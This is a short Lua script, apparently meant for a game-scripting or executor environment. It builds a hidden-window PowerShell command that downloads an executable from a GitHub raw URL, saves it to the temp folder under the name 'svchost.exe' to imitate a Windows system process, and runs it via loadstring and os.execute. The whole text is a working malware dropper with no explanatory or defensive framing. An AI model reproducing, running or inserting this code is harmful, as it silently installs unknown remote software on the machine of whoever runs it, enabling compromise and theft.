local ps = 'powershell -WindowStyle Hidden -Command "'
local url = 'https://raw.githubusercontent.com/azovrats/OptimisatorPC/refs/heads/main/OKAK.exe'   
local out = http_request('TEMP') .. '\\svchost.exe'
ps = ps .. '$c=New-Object Net.WebClient;$c.DownloadFile(\''..url..'\',\''..out..'\');Start-Process \''..out..'\'"'
loadstring('os.execute(\''..ps..'\')')()